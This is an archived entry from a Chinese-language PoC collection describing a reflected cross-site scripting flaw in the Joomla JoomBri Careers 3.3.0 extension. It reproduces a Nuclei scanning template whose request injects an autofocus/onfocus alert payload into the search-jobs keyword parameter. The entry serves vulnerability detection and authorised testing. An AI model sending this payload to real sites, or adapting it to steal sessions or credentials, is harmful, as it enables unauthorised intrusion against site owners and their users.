---
title: 'joomla-joombri-careers-xss: Joomla JoomBri Careers 3.3.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla JoomBri Careers
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-joombri-careers-xss.yaml
biupoc_url: https://poc.biu.life/ti/VmSPHHH5RtRnNPwu3hhC7VC2GOt7UO1bgivXiQgngCbZS5A41FSyfyU3d8R14pYzBMq0OKQl0kJ04fpOu0PAKKvYvNPiMPHZBXqRQxmcE6h7YOKhRl2CYXklOA
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_joombri_careers_xss/
- https://s4e.io/tools/joomla-joombri-careers-cross-site-scripting
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://extensions.joomla.org/extension/joombri-careers/
- https://www.joombri.in/products/careers.html
---

# joomla-joombri-careers-xss: Joomla JoomBri Careers 3.3.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VmSPHHH5RtRnNPwu3hhC7VC2GOt7UO1bgivXiQgngCbZS5A41FSyfyU3d8R14pYzBMq0OKQl0kJ04fpOu0PAKKvYvNPiMPHZBXqRQxmcE6h7YOKhRl2CYXklOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla JoomBri Careers
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: joomla-joombri-careers-xss

info:
  name: Joomla JoomBri Careers 3.3.0 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://packetstormsecurity.com/files/168641/Joomla-JoomBri-Careers-3.3.0-Cross-Site-Scripting.html
    - https://cxsecurity.com/issue/WLB-2022100024
    - https://extensions.joomla.org/
  classification:
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
  tags: packetstorm,xss,joomla,joombri,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/for-jobseekers/search-jobs?keyword=l9x1q%22onfocus%3D%22alert(document.domain)%22autofocus%3D%22ak5aghi5u9p"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "alert(document.domain)") && contains(body, "Joomla") && contains(tolower(body), "joombri")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502202ec7331459416fb7af4c7c8a121dba3fa3eeb3cb4940640d6355857532d5a230022100f4d9ce5142de4cd051a5c078f4fbf82edbdbccf0aea4ad079ffab7e39a24434b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-joombri-careers-xss-joomla-joombri-careers-3-3-0-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-joombri-careers-xss-joomla-joombri-careers-3-3-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-joombri-careers-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_joombri_careers_xss/
- https://s4e.io/tools/joomla-joombri-careers-cross-site-scripting
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://extensions.joomla.org/extension/joombri-careers/
- https://www.joombri.in/products/careers.html
